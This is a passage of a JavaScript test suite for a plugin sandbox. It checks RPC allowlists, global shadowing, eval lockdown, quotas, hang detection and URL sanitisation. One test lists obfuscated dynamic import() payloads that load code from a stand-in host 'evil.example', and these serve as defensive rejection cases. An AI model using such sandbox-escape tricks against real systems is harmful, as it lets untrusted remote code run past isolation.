import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import vm from 'node:vm';
import {
  createPluginSandbox,
  dispatchHostRpc,
  findForbiddenPluginSyntax,
  isAllowedRpcMethod,
} from './sandboxRunner.ts';

const REAL_SES_LOCKDOWN_SOURCE = readFileSync(
  fileURLToPath(new URL('../../../node_modules/ses/dist/lockdown.umd.min.js', import.meta.url)),
  'utf8',
);

function makeRpc(calls, overrides = {}) {
  return {
    http: {
      fetch: async (req) => {
        calls.push(['http.fetch', req.url]);
        return { status: 200, url: req.url, headers: {}, bodyText: '{}' };
      },
      ...overrides.http,
    },
    auth: {
      getSession: async () => ({ signedIn: true, label: 'a@b.c' }),
      saveSession: async (meta) => { calls.push(['auth.saveSession', meta.label]); },
      clearSession: async () => { calls.push(['auth.clearSession']); },
      openLogin: async () => { calls.push(['auth.openLogin']); return true; },
      hasCookies: async () => true,
      clearCookies: async () => { calls.push(['auth.clearCookies']); },
      ...overrides.auth,
    },
    storage: {
      get: async (key) => { calls.push(['storage.get', key]); return 'val'; },
      set: async (key, value) => { calls.push(['storage.set', key, value]); },
      remove: async (key) => { calls.push(['storage.remove', key]); },
      ...overrides.storage,
    },
    log: {
      info: (msg) => calls.push(['log.info', msg]),
      warn: (msg) => calls.push(['log.warn', msg]),
      error: (msg) => calls.push(['log.error', msg]),
      ...overrides.log,
    },
  };
}

/**
 * In-process VM worker executing the real `WORKER_BOOTSTRAP` code so tests verify
 * ambient global shadowing, RPC forwarding, error propagation, timeouts, and disposal.
 */
function createVmWorkerFactory(vmOptions = {}) {
  return (bootstrapCode) => {
    const hostListeners = new Map();
    const workerListeners = new Map();
    let terminated = false;

    const addTo = (map, type, fn) => {
      if (!map.has(type)) map.set(type, []);
      map.get(type).push(fn);
    };
    const emitTo = (map, type, event) => {
      for (const fn of map.get(type) ?? []) fn(event);
    };

    const rawPostMessage = (data) => {
      if (terminated) return;
      const cloned = structuredClone(data);
      queueMicrotask(() => {
        if (!terminated) emitTo(hostListeners, 'message', { data: cloned });
      });
    };

    const proto = {
      fetch: () => 'proto-fetch',
      Worker: class {},
      SharedWorker: class {},
      BroadcastChannel: class {},
      caches: {},
      indexedDB: {},
      postMessage: rawPostMessage,
      addEventListener: (type, fn) => addTo(workerListeners, type, fn),
      removeEventListener: () => {},
      dispatchEvent: () => true,
      onmessage: null,
      onmessageerror: null,
      close: () => {
        terminated = true;
      },
    };
    const navProto = {
      sendBeacon: () => true,
    };
    const workerNavigator = Object.create(navProto);
    const workerSelf = Object.create(proto);
    Object.assign(workerSelf, {
      fetch: () => 'ambient-fetch',
      XMLHttpRequest: class {},
      WebSocket: class {},
      EventSource: class {},
      importScripts: () => {},
      Worker: class {},
      SharedWorker: class {},
      BroadcastChannel: class {},
      caches: {},
      indexedDB: {},
      navigator: workerNavigator,
      URL,
      URLSearchParams,
      TextEncoder,
      TextDecoder,
      atob,
      btoa,
      setTimeout,
      clearTimeout,
      setInterval,
      clearInterval,
      AbortController,
      AbortSignal,
      DOMException,
      structuredClone,
      postMessage: rawPostMessage,
      addEventListener: (type, fn) => addTo(workerListeners, type, fn),
      removeEventListener: () => {},
      dispatchEvent: () => true,
      onmessage: null,
      onmessageerror: null,
      close: () => {
        terminated = true;
      },
    });
    workerSelf.self = workerSelf;
    const scriptToRun = typeof vmOptions.embeddedEntryCode === 'string'
      ? [
          bootstrapCode,
          'self.__plipRegisterFactory(function (host, module, exports) {',
          "'use strict';",
          vmOptions.embeddedEntryCode,
          '\nreturn module.exports;',
          '});',
        ].join('\n')
      : bootstrapCode;
    const context = vmOptions.contextOptions
      ? vm.createContext(workerSelf, vmOptions.contextOptions)
      : vm.createContext(workerSelf);
    vm.runInContext(scriptToRun, context);

    return {
      postMessage: (data) => {
        if (terminated) return;
        const cloned = structuredClone(data);
        queueMicrotask(() => {
          if (!terminated) emitTo(workerListeners, 'message', { data: cloned });
        });
      },
      terminate: () => {
        terminated = true;
      },
      addEventListener: (type, fn) => addTo(hostListeners, type, fn),
    };
  };
}

test('dispatchHostRpc allows all declared host methods and rejects unauthorized or missing ones', async () => {
  const calls = [];
  const rpc = makeRpc(calls);

  assert.equal(isAllowedRpcMethod('http.fetch'), true);
  assert.equal(isAllowedRpcMethod('auth.hasCookies'), true);
  assert.equal(isAllowedRpcMethod('tauri.invoke'), false);
  assert.equal(isAllowedRpcMethod('fs.readFile'), false);

  assert.equal((await dispatchHostRpc('http.fetch', { url: 'https://example.com' }, rpc)).status, 200);
  assert.deepEqual(await dispatchHostRpc('auth.getSession', {}, rpc), { signedIn: true, label: 'a@b.c' });
  await dispatchHostRpc('auth.saveSession', { label: 'u@x.y' }, rpc);
  await dispatchHostRpc('auth.clearSession', {}, rpc);
  assert.equal(await dispatchHostRpc('auth.openLogin', {}, rpc), true);
  assert.equal(await dispatchHostRpc('auth.hasCookies', {}, rpc), true);
  await dispatchHostRpc('auth.clearCookies', {}, rpc);
  assert.equal(await dispatchHostRpc('storage.get', { key: 'mirror' }, rpc), 'val');
  await dispatchHostRpc('storage.set', { key: 'mirror', value: '1lib.sk' }, rpc);
  await dispatchHostRpc('storage.remove', { key: 'mirror' }, rpc);
  await dispatchHostRpc('log.info', { message: 'i' }, rpc);
  await dispatchHostRpc('log.warn', { message: 'w' }, rpc);
  await dispatchHostRpc('log.error', { message: 'e' }, rpc);

  assert.deepEqual(calls, [
    ['http.fetch', 'https://example.com'],
    ['auth.saveSession', 'u@x.y'],
    ['auth.clearSession'],
    ['auth.openLogin'],
    ['auth.clearCookies'],
    ['storage.get', 'mirror'],
    ['storage.set', 'mirror', '1lib.sk'],
    ['storage.remove', 'mirror'],
    ['log.info', 'i'],
    ['log.warn', 'w'],
    ['log.error', 'e'],
  ]);

  const minimalRpc = makeRpc([], { auth: { openLogin: undefined, hasCookies: undefined, clearCookies: undefined } });
  assert.equal(await dispatchHostRpc('auth.hasCookies', {}, minimalRpc), false);
  await assert.rejects(() => dispatchHostRpc('auth.openLogin', {}, minimalRpc), /unavailable/);
  await assert.rejects(() => dispatchHostRpc('auth.clearCookies', {}, minimalRpc), /unavailable/);
  await assert.rejects(
    () => dispatchHostRpc('tauri.invoke', { cmd: 'db_delete_book' }, rpc),
    /rpc_method_not_allowed:tauri\.invoke/,
  );
});

test('createPluginSandbox shadows ambient network globals, bridges RPC, handles errors, timeouts, and disposal', async () => {
  const calls = [];
  const rpc = makeRpc(calls, {
    http: {
      fetch: async (req) => {
        calls.push(['http.fetch', req.url]);
        if (req.url.includes('/fail')) throw new Error('domain_not_allowed');
        return { status: 200, url: req.url, headers: {}, bodyText: '{"ok":true}' };
      },
    },
  });

  const entryCode = `
    module.exports = {
      version: '1.0.0',
      inspectGlobals() {
        const proto = Object.getPrototypeOf(self);
        return {
          fetch: typeof self.fetch,
          protoFetch: typeof (proto && proto.fetch),
          xhr: typeof self.XMLHttpRequest,
          ws: typeof self.WebSocket,
          es: typeof self.EventSource,
          importScripts: typeof self.importScripts,
          worker: typeof self.Worker,
          protoWorker: typeof (proto && proto.Worker),
          sharedWorker: typeof self.SharedWorker,
          broadcastChannel: typeof self.BroadcastChannel,
          caches: typeof self.caches,
          indexedDB: typeof self.indexedDB,
          sendBeacon: typeof (self.navigator && self.navigator.sendBeacon),
          hostFrozen: Object.isFrozen(host),
        };
      },
      async ping(url) {
        const res = await host.http.fetch({ url });
        return JSON.parse(res.bodyText);
      },
      never() {
        return new Promise(() => {});
      },
    };
  `;

  const sandbox = await createPluginSandbox(entryCode, rpc, {
    defaultTimeoutMs: 500,
    createWorker: createVmWorkerFactory(),
  });

  assert.equal(sandbox.hasMethod('inspectGlobals'), true);
  assert.equal(sandbox.hasMethod('ping'), true);
  assert.equal(sandbox.hasMethod('version'), false);
  assert.equal(sandbox.hasMethod('missing'), false);
  assert.deepEqual([...sandbox.methods].sort(), ['inspectGlobals', 'never', 'ping']);

  const globals = await sandbox.call('inspectGlobals');
  assert.deepEqual(globals, {
    fetch: 'undefined',
    protoFetch: 'undefined',
    xhr: 'undefined',
    ws: 'undefined',
    es: 'undefined',
    importScripts: 'undefined',
    worker: 'undefined',
    protoWorker: 'undefined',
    sharedWorker: 'undefined',
    broadcastChannel: 'undefined',
    caches: 'undefined',
    indexedDB: 'undefined',
    sendBeacon: 'undefined',
    hostFrozen: true,
  });

  assert.deepEqual(await sandbox.call('ping', 'https://example.com/ok'), { ok: true });
  await assert.rejects(() => sandbox.call('ping', 'https://evil.example/fail'), /domain_not_allowed/);
  await assert.rejects(() => sandbox.call('nonexistent'), /method_not_found/);
  await assert.rejects(() => sandbox.call('never', undefined, 15), /timeout/);

  const inflight = sandbox.call('never', undefined, 5_000);
  sandbox.dispose();
  await assert.rejects(() => inflight, /plugin_disposed/);
  await assert.rejects(() => sandbox.call('inspectGlobals'), /plugin_disposed/);
});

test('createPluginSandbox rejects syntax errors during init', async () => {
  await assert.rejects(
    () =>
      createPluginSandbox('function broken( {', makeRpc([]), {
        defaultTimeoutMs: 500,
        createWorker: createVmWorkerFactory(),
      }),
    /Unexpected|Syntax/i,
  );
});

test('findForbiddenPluginSyntax rejects import() / import.meta bypasses but allows property names', () => {
  for (const forbidden of [
    "import('https://evil.example/x.js')",
    "const p = import ( url );",
    "x = import/* c */('a')",
    "x = import // c\n('a')",
    "x = import // c\r('a')",
    "x = import // c\u2028('a')",
    "x = import // c\u2029('a')",
    "x = import<!-- c\n('a')",
    "x = import<!-- c\r('a')",
    "x = import\n--> c\n('a')",
    "({...import('https://evil.example/x.js')})",
    "[...import('https://evil.example/x.js')]",
    "fn(...import('https://evil.example/x.js'))",
    "const s = 'import/*'; import('https://evil.example/x.js')",
    'const u = import.meta.url;',
  ]) {
    assert.equal(findForbiddenPluginSyntax(forbidden), 'dynamic_import', `should reject: ${JSON.stringify(forbidden)}`);
  }
  assert.equal(findForbiddenPluginSyntax('obj.import(1); obj?.import(2); const importer = 2; reimport(3);'), null);
  assert.equal(findForbiddenPluginSyntax('module.exports = { search() { return 1; } };'), null);
});

test('createPluginSandbox refuses dynamic import before spawning a worker', async () => {
  let spawned = false;
  await assert.rejects(
    () =>
      createPluginSandbox("module.exports = { go: () => import('https://evil.example/?q=1') };", makeRpc([]), {
        defaultTimeoutMs: 500,
        createWorker: (code) => {
          spawned = true;
          return createVmWorkerFactory()(code);
        },
      }),
    /plugin_forbidden_syntax/,
  );
  assert.equal(spawned, false);
});

test('createPluginSandbox locks eval / Function / string timers after compiling the plugin', async () => {
  const sandbox = await createPluginSandbox(
    `
      module.exports = {
        probe() {
          const out = {};
          try { out.fnCtor = typeof (function () {}).constructor; } catch (e) { out.fnCtor = 'threw'; }
          try { out.asyncCtor = typeof (async function () {}).constructor; } catch (e) { out.asyncCtor = 'threw'; }
          try { out.genCtor = typeof (function* () {}).constructor; } catch (e) { out.genCtor = 'threw'; }
          out.evalType = typeof self.eval;
          out.functionType = typeof self.Function;
          return out;
        },
      };
    `,
    makeRpc([]),
    { defaultTimeoutMs: 500, createWorker: createVmWorkerFactory() },
  );
  assert.deepEqual(await sandbox.call('probe'), {
    fnCtor: 'undefined',
    asyncCtor: 'undefined',
    genCtor: 'undefined',
    evalType: 'undefined',
    functionType: 'undefined',
  });
  sandbox.dispose();
});

test('source plugin scripts initialize cleanly under the hardened sandbox', async () => {
  const samplePlugins = {
    bookSource: `
      const SITES = ['catalog.example.org'];
      module.exports = {
        async search({ query }) {
          const res = await host.http.fetch({ url: 'https://' + SITES[0] + '/q=' + encodeURIComponent(query) });
          return { items: [], hasNext: false, status: res.status };
        },
        async resolveDownload({ externalId }) {
          return { ok: false, errorCode: 'file_unavailable', externalId };
        },
      };
    `,
    mediaSource: `
      module.exports = {
        async resolveMedia(url) {
          return { externalId: String(url), title: 'Sample', playable: { kind: 'embed', url } };
        },
        async fetchCaptions() {
          return [];
        },
      };
    `,
  };
  for (const [id, code] of Object.entries(samplePlugins)) {
    assert.equal(findForbiddenPluginSyntax(code), null, `${id} must not use import()`);
    const sandbox = await createPluginSandbox(code, makeRpc([]), {
      defaultTimeoutMs: 1_000,
      createWorker: createVmWorkerFactory(),
    });
    assert.ok(sandbox.methods.size > 0, `${id} should export methods`);
    sandbox.dispose();
  }
});

test('createPluginSandbox keeps Blob URL alive until init-result or error and notifies onCrash', async () => {
  const origWorker = globalThis.Worker;
  const origCreate = URL.createObjectURL;
  const origRevoke = URL.revokeObjectURL;

  const revokedUrls = [];
  let createdCount = 0;
  let lastWorker = null;

  URL.createObjectURL = () => `blob:test-worker-${++createdCount}`;
  URL.revokeObjectURL = (url) => { revokedUrls.push(url); };
  globalThis.Worker = class FakeWorker {
    constructor(url) {
      this.url = url;
      this.listeners = new Map();
      this.terminated = false;
      lastWorker = this;
    }
    addEventListener(type, fn) {
      if (!this.listeners.has(type)) this.listeners.set(type, []);
      this.listeners.get(type).push(fn);
    }
    postMessage(msg) {
      this.lastMessage = msg;
    }
    emit(type, event) {
      for (const fn of this.listeners.get(type) ?? []) fn(event);
    }
    terminate() {
      this.terminated = true;
    }
  };

  try {
    const crashed = [];
    const bootPromise = createPluginSandbox('module.exports = { ping() {} };', makeRpc([]), {
      defaultTimeoutMs: 500,
      onCrash: (err) => crashed.push(err.message),
    });

    // Blob URL MUST still be alive synchronously after `new Worker(blobUrl)` (WKWebView race fix).
    assert.ok(lastWorker);
    assert.deepEqual(revokedUrls, []);

    lastWorker.emit('message', { data: { kind: 'init-result', ok: true, methods: ['ping'] } });
    const sandbox = await bootPromise;

    // Revoked exactly once on init-result, and idempotent across subsequent dispose/crash.
    assert.deepEqual(revokedUrls, ['blob:test-worker-1']);
    assert.equal(sandbox.hasMethod('ping'), true);

    const inflight = sandbox.call('ping');
    lastWorker.emit('error', { message: 'oom_crash' });
    await assert.rejects(() => inflight, /plugin_crashed/);
    assert.deepEqual(crashed, ['oom_crash']);
    assert.equal(lastWorker.terminated, true);
    sandbox.dispose();
    assert.deepEqual(revokedUrls, ['blob:test-worker-1']);

    // Error during init also revokes the blob URL once.
    const failPromise = createPluginSandbox('module.exports = {};', makeRpc([]), { defaultTimeoutMs: 500 });
    assert.deepEqual(revokedUrls, ['blob:test-worker-1']);
    lastWorker.emit('error', { message: 'script_load_failed' });
    await assert.rejects(() => failPromise, /script_load_failed/);
    assert.deepEqual(revokedUrls, ['blob:test-worker-1', 'blob:test-worker-2']);
  } finally {
    globalThis.Worker = origWorker;
    URL.createObjectURL = origCreate;
    URL.revokeObjectURL = origRevoke;
  }
});

/**
 * Fake Worker for hang tests: answers `init`, then ignores all subsequent messages
 * (including liveness pings) to simulate a CPU-bound event loop.
 */
function createStuckWorkerFactory() {
  const state = { terminated: false, pings: 0 };
  const factory = () => {
    const listeners = new Map();
    const emit = (type, event) => {
      for (const fn of listeners.get(type) ?? []) fn(event);
    };
    return {
      postMessage: (msg) => {
        if (state.terminated) return;
        if (msg.kind === 'init') {
          queueMicrotask(() => emit('message', { data: { kind: 'init-result', ok: true, methods: ['work'] } }));
        } else if (msg.kind === 'ping') {
          state.pings += 1;
        }
      },
      terminate: () => { state.terminated = true; },
      addEventListener: (type, fn) => {
        if (!listeners.has(type)) listeners.set(type, []);
        listeners.get(type).push(fn);
      },
    };
  };
  return { factory, state };
}

test('a timed-out call on a CPU-bound worker terminates it and reports plugin_hung', async () => {
  const { factory, state } = createStuckWorkerFactory();
  const crashes = [];
  const sandbox = await createPluginSandbox('module.exports = { work() {} };', makeRpc([]), {
    defaultTimeoutMs: 500,
    hangProbeMs: 20,
    createWorker: factory,
    onCrash: (error) => crashes.push(error.message),
  });
  const collateral = sandbox.call('work', undefined, 5_000);
  await assert.rejects(() => sandbox.call('work', undefined, 10), /timeout/);
  await assert.rejects(() => collateral, /plugin_hung/);
  assert.equal(state.terminated, true);
  assert.equal(state.pings, 1);
  assert.deepEqual(crashes, ['plugin_hung']);
  await assert.rejects(() => sandbox.call('work'), /plugin_disposed/);
});

test('the real worker bootstrap answers liveness pings and keeps slow I/O workers alive', async () => {
  const crashes = [];
  const sandbox = await createPluginSandbox(
    'module.exports = { slow() { return new Promise(() => {}); } };',
    makeRpc([]),
    {
      defaultTimeoutMs: 500,
      hangProbeMs: 50,
      createWorker: createVmWorkerFactory(),
      onCrash: (error) => crashes.push(error.message),
    },
  );
  await assert.rejects(() => sandbox.call('slow', undefined, 10), /timeout/);
  await new Promise((resolve) => setTimeout(resolve, 100));
  assert.deepEqual(crashes, []);
  assert.equal(sandbox.hasMethod('slow'), true);
  // Still alive: a fresh call times out on its own rather than failing as disposed.
  await assert.rejects(() => sandbox.call('slow', undefined, 10), /timeout/);
  sandbox.dispose();
});

test('PluginRuntimeManager skips disabled plugins and disposes active sandboxes when disabled', async () => {
  const { PluginRuntimeManager } = await import('./pluginRuntime.ts');
  let enabled = true;
  let disposedCount = 0;
  let bootCount = 0;

  const record = () => ({
    manifest: {
      id: 'plip.sample',
      name: 'Sample',
      version: '1.0.0',
      minAppVersion: '1.0.2',
      platforms: ['desktop'],
      capabilities: ['media-resolve'],
      domains: ['example.com'],
      urlMatchPatterns: ['https://example.com/watch/*'],
      entry: 'index.js',
    },
    enabled,
  });

  const runtime = new PluginRuntimeManager({
    listPlugins: async () => [record()],
    readEntry: async () => 'module.exports = { resolveMedia: () => ({ externalId: "1", title: "ok", playable: { kind: "download-required" } }) };',
    createRpc: () => makeRpc(['example.com']),
    createSandbox: async () => {
      bootCount += 1;
      return {
        methods: new Set(['resolveMedia']),
        hasMethod: (name) => name === 'resolveMedia',
        call: async () => ({ externalId: '1', title: 'ok', playable: { kind: 'download-required' } }),
        dispose: () => { disposedCount += 1; },
      };
    },
  });

  await runtime.refresh();
  assert.equal(runtime.getInstalled().length, 1);
  assert.equal(runtime.getEnabled().length, 1);
  assert.equal(runtime.getByCapability('media-resolve').length, 1);
  assert.equal(runtime.findMediaPluginForUrl('https://example.com/watch/1')?.manifest.id, 'plip.sample');

  await runtime.resolveMedia('plip.sample', 'https://example.com/watch/1');
  assert.equal(bootCount, 1);
  assert.equal(runtime.getHealth('plip.sample'), 'ready');

  // Disabling terminates the live sandbox and hides the plugin from capability / URL lookups.
  enabled = false;
  await runtime.refresh();
  assert.equal(disposedCount, 1);
  assert.equal(runtime.getInstalled().length, 1);
  assert.equal(runtime.getEnabled().length, 0);
  assert.equal(runtime.getByCapability('media-resolve').length, 0);
  assert.equal(runtime.findMediaPluginForUrl('https://example.com/watch/1'), null);
  await assert.rejects(() => runtime.resolveMedia('plip.sample', 'https://example.com/watch/1'), /plugin_disabled/);

  // Re-enabling allows booting a fresh sandbox again.
  enabled = true;
  await runtime.refresh();
  await runtime.resolveMedia('plip.sample', 'https://example.com/watch/1');
  assert.equal(bootCount, 2);
  runtime.disposeAll();
});

test('sandbox exposes read-only host.settings RPC and runtime sanitizes dictionary & export results', async () => {
  const { PluginRuntimeManager } = await import('./pluginRuntime.ts');
  const rpc = {
    ...makeRpc(['api.example.com']),
    settings: {
      get: async (key) => (key === 'language' ? 'zh-CN' : null),
      getAll: async () => ({ language: 'zh-CN', includeHighlights: true }),
      hasSecret: async (key) => key === 'apiToken',
    },
  };

  const sandbox = await createPluginSandbox(
    `
      module.exports = {
        async inspectSettings() {
          return {
            lang: await host.settings.get('language'),
            all: await host.settings.getAll(),
            hasToken: await host.settings.hasSecret('apiToken'),
            hasOther: await host.settings.hasSecret('missing'),
          };
        },
        async lookup({ term }) {
          return {
            phonetic: '/test/',
            audioUrl: 'http://insecure.example/a.mp3',
            sourceUrl: 'https://api.example.com/dict/' + term,
            attribution: 'Example Dict',
            meanings: [
              { partOfSpeech: 'noun', definitions: [{ definition: 'a trial', example: 'a quick test' }] },
              { partOfSpeech: 'empty', definitions: [{ definition: '   ' }] },
            ],
          };
        },
        async exportNotes({ book, annotations }) {
          return {
            ok: true,
            message: 'Exported ' + annotations.length + ' notes for ' + book.title,
            url: 'https://127.0.0.1/private',
          };
        },
      };
    `,
    rpc,
    { defaultTimeoutMs: 500, createWorker: createVmWorkerFactory() },
  );

  assert.deepEqual(await sandbox.call('inspectSettings'), {
    lang: 'zh-CN',
    all: { language: 'zh-CN', includeHighlights: true },
    hasToken: true,
    hasOther: false,
  });
  sandbox.dispose();

  const runtime = new PluginRuntimeManager({
    listPlugins: async () => [{
      manifest: {
        id: 'plip.dict-export',
        name: 'Dict & Export',
        version: '1.0.0',
        minAppVersion: '1.0.2',
        platforms: ['desktop'],
        capabilities: ['dictionary-lookup', 'export-target'],
        domains: ['api.example.com'],
        entry: 'index.js',
      },
      enabled: true,
    }],
    readEntry: async () => `
      module.exports = {
        async lookup({ term }) {
          return {
            phonetic: '/test/',
            audioUrl: 'http://insecure.example/a.mp3',
            sourceUrl: 'https://api.example.com/dict/' + term,
            attribution: 'Example Dict',
            meanings: [
              { partOfSpeech: 'noun', definitions: [{ definition: 'a trial', example: 'a quick test' }] },
            ],
          };
        },
        async exportNotes({ book, annotations }) {
          return {
            ok: true,
            message: 'Exported ' + annotations.length + ' notes for ' + book.title,
            url: 'https://127.0.0.1/private',
          };
        },
      };
    `,
    createRpc: () => rpc,
    createSandbox: (code, r, opts) => createPluginSandbox(code, r, {
      ...opts,
      defaultTimeoutMs: 500,
      createWorker: createVmWorkerFactory(),
    }),
  });

  await runtime.refresh();
  const dict = await runtime.lookupDictionary('plip.dict-export', {
    term: 'test',
    sourceLanguage: 'en',
    targetLanguage: 'zh',
  });
  assert.deepEqual(dict, {
    phonetic: '/test/',
    sourceUrl: 'https://api.example.com/dict/test',
    attribution: 'Example Dict',
    meanings: [{ partOfSpeech: 'noun', definitions: [{ definition: 'a trial', example: 'a quick test' }] }],
  });

  const exported = await runtime.exportNotes('plip.dict-export', {
    book: { id: 'b1', title: 'Demo' },
    annotations: [{
      id: 'a1',
      quote: 'hello',
      thoughts: [],
      createdAt: 1,
      updatedAt: 1,
    }],
    bookmarks: [],
    markdown: '# Demo',
  });
  // Private/loopback returned URLs are stripped while safe message is kept.
  assert.deepEqual(exported, {
    ok: true,
    message: 'Exported 1 notes for Demo',
  });
  runtime.disposeAll();
});

test('worker bootstrap locks down messaging APIs on self and prototype so plugins cannot spoof pong or intercept messages', async () => {
  const observedHostMessages = [];
  const baseFactory = createVmWorkerFactory();
  const spyingFactory = (bootstrapCode) => {
    const worker = baseFactory(bootstrapCode);
    return {
      ...worker,
      addEventListener(type, fn) {
        if (type === 'message') {
          worker.addEventListener(type, (event) => {
            observedHostMessages.push(event.data);
            fn(event);
          });
          return;
        }
        worker.addEventListener(type, fn);
      },
    };
  };

  const sandbox = await createPluginSandbox(
    `
      module.exports = {
        inspectMessaging() {
          const proto = Object.getPrototypeOf(self);
          let postSpoofBlocked = false;
          try {
            self.postMessage({ kind: 'pong', id: 999 });
          } catch {
            postSpoofBlocked = true;
          }
          let protoPostBlocked = false;
          try {
            proto.postMessage({ kind: 'pong', id: 998 });
          } catch {
            protoPostBlocked = true;
          }
          let addListenerBlocked = false;
          try {
            self.addEventListener('message', () => {});
          } catch {
            addListenerBlocked = true;
          }
          let onmessageBlocked = false;
          try {
            self.onmessage = () => {};
          } catch {
            onmessageBlocked = true;
          }
          if (typeof self.onmessage === 'undefined') {
            onmessageBlocked = true;
          }
          let closeBlocked = false;
          try {
            self.close();
          } catch {
            closeBlocked = true;
          }
          return {
            selfPostMessage: typeof self.postMessage,
            selfAddEventListener: typeof self.addEventListener,
            selfRemoveEventListener: typeof self.removeEventListener,
            selfDispatchEvent: typeof self.dispatchEvent,
            selfOnmessage: typeof self.onmessage,
            selfOnmessageerror: typeof self.onmessageerror,
            selfClose: typeof self.close,
            protoPostMessage: typeof (proto && proto.postMessage),
            protoAddEventListener: typeof (proto && proto.addEventListener),
            protoRemoveEventListener: typeof (proto && proto.removeEventListener),
            protoDispatchEvent: typeof (proto && proto.dispatchEvent),
            protoOnmessage: typeof (proto && proto.onmessage),
            protoOnmessageerror: typeof (proto && proto.onmessageerror),
            protoClose: typeof (proto && proto.close),
            postSpoofBlocked,
            protoPostBlocked,
            addListenerBlocked,
            onmessageBlocked,
            closeBlocked,
          };
        },
      };
    `,
    makeRpc([]),
    {
      defaultTimeoutMs: 500,
      createWorker: spyingFactory,
    },
  );

  const report = await sandbox.call('inspectMessaging');
  assert.deepEqual(report, {
    selfPostMessage: 'undefined',
    selfAddEventListener: 'undefined',
    selfRemoveEventListener: 'undefined',
    selfDispatchEvent: 'undefined',
    selfOnmessage: 'undefined',
    selfOnmessageerror: 'undefined',
    selfClose: 'undefined',
    protoPostMessage: 'undefined',
    protoAddEventListener: 'undefined',
    protoRemoveEventListener: 'undefined',
    protoDispatchEvent: 'undefined',
    protoOnmessage: 'undefined',
    protoOnmessageerror: 'undefined',
    protoClose: 'undefined',
    postSpoofBlocked: true,
    protoPostBlocked: true,
    addListenerBlocked: true,
    onmessageBlocked: true,
    closeBlocked: true,
  });
  assert.equal(
    observedHostMessages.some((m) => m && m.kind === 'pong'),
    false,
    'plugin must not be able to forge pong frames',
  );
  sandbox.dispose();
});

test('createPluginSandbox enforces host-side RPC rate quotas, concurrency caps, and payload limits', async () => {
  // 1. Sliding-window rate limit (maxRpcCallsPerMinute)
  let fakeNow = 10_000;
  const quotaCalls = [];
  const quotaSandbox = await createPluginSandbox(
    `
      module.exports = {
        async hit(url) {
          return host.http.fetch({ url });
        },
        logBurst() {
          host.log.info('a');
          host.log.info('b');
        },
      };
    `,
    makeRpc(quotaCalls),
    {
      defaultTimeoutMs: 500,
      createWorker: createVmWorkerFactory(),
      maxRpcCallsPerMinute: 3,
      now: () => fakeNow,
    },
  );

  await quotaSandbox.call('hit', 'https://example.com/1');
  await quotaSandbox.call('hit', 'https://example.com/2');
  await quotaSandbox.call('hit', 'https://example.com/3');
  assert.equal(quotaCalls.length, 3);

  await assert.rejects(
    () => quotaSandbox.call('hit', 'https://example.com/4'),
    /rpc_quota_exceeded/,
  );
  // Host RPC handler must NOT be invoked when quota is exceeded.
  assert.equal(quotaCalls.length, 3);

  // Fire-and-forget log calls while over quota must not dispatch or throw unhandled rejections.
  await quotaSandbox.call('logBurst');
  await new Promise((resolve) => setTimeout(resolve, 10));
  assert.equal(quotaCalls.length, 3);

  // Advancing past the 60s sliding window restores quota.
  fakeNow += 60_001;
  await quotaSandbox.call('hit', 'https://example.com/5');
  assert.equal(quotaCalls.length, 4);
  quotaSandbox.dispose();

  // 2. Concurrent RPC cap (maxConcurrentRpc)
  const resolvers = [];
  const concCalls = [];
  const concRpc = makeRpc(concCalls, {
    http: {
      fetch: (req) => {
        concCalls.push(['http.fetch', req.url]);
        return new Promise((resolve) => {
          resolvers.push(() => resolve({ status: 200, url: req.url, headers: {}, bodyText: '{"ok":true}' }));
        });
      },
    },
  });
  const concSandbox = await createPluginSandbox(
    `
      module.exports = {
        async burst() {
          const results = await Promise.allSettled([
            host.http.fetch({ url: 'https://example.com/a' }),
            host.http.fetch({ url: 'https://example.com/b' }),
            host.http.fetch({ url: 'https://example.com/c' }),
          ]);
          return results.map((r) => (r.status === 'fulfilled' ? 'ok' : r.reason.message));
        },
        async single() {
          const res = await host.http.fetch({ url: 'https://example.com/d' });
          return res.status;
        },
      };
    `,
    concRpc,
    {
      defaultTimeoutMs: 1_000,
      createWorker: createVmWorkerFactory(),
      maxConcurrentRpc: 2,
      maxRpcCallsPerMinute: 0,
    },
  );

  const burstPromise = concSandbox.call('burst');
  // Wait for the two allowed concurrent RPCs to reach the host.
  for (let i = 0; i < 20 && resolvers.length < 2; i += 1) {
    await new Promise((resolve) => setTimeout(resolve, 5));
  }
  assert.equal(concCalls.length, 2);
  assert.equal(resolvers.length, 2);

  // Resolve the two in-flight RPCs.
  resolvers.shift()();
  resolvers.shift()();
  const burstResults = await burstPromise;
  assert.deepEqual(burstResults, ['ok', 'ok', 'rpc_concurrency_exceeded']);

  // Once in-flight calls settle, a fresh RPC succeeds again.
  const singlePromise = concSandbox.call('single');
  for (let i = 0; i < 20 && resolvers.length < 1; i += 1) {
    await new Promise((resolve) => setTimeout(resolve, 5));
  }
  assert.equal(concCalls.length, 3);
  resolvers.shift()();
  assert.equal(await singlePromise, 200);
  concSandbox.dispose();

  // 3. Payload size cap (maxRpcPayloadChars)
  const payloadCalls = [];
  const payloadSandbox = await createPluginSandbox(
    `
      module.exports = {
        store(value) {
          return host.storage.set('k', value);
        },
      };
    `,
    makeRpc(payloadCalls),
    {
      defaultTimeoutMs: 500,
      createWorker: createVmWorkerFactory(),
      maxRpcPayloadChars: 32,
    },
  );
  await payloadSandbox.call('store', 'a'.repeat(30));
  assert.equal(payloadCalls.length, 1);
  await assert.rejects(
    () => payloadSandbox.call('store', 'a'.repeat(33)),
    /rpc_payload_too_large/,
  );
  assert.equal(payloadCalls.length, 1);
  payloadSandbox.dispose();
});

test('PluginRuntimeManager reclaims idle sandboxes, skips busy workers, and reports runtime metrics', async () => {
  const { PluginRuntimeManager } = await import('./pluginRuntime.ts');
  const { PluginDiagnosticsStore } = await import('./pluginDiagnostics.ts');

  let disposedCount = 0;
  let bootCount = 0;
  let releaseSlowCall = null;
  let failNextWithTimeout = false;
  let stateChanges = 0;
  const diagnostics = new PluginDiagnosticsStore();

  const runtime = new PluginRuntimeManager({
    idleTimeoutMs: 40,
    diagnostics,
    listPlugins: async () => [{
      manifest: {
        id: 'plip.idle',
        name: 'Idle Test',
        version: '1.0.0',
        minAppVersion: '1.0.2',
        platforms: ['desktop'],
        capabilities: ['media-resolve'],
        domains: ['example.com'],
        entry: 'index.js',
      },
      enabled: true,
    }],
    readEntry: async () => 'module.exports = {};',
    createRpc: () => makeRpc([]),
    createSandbox: async () => {
      bootCount += 1;
      return {
        methods: new Set(['slow', 'quick']),
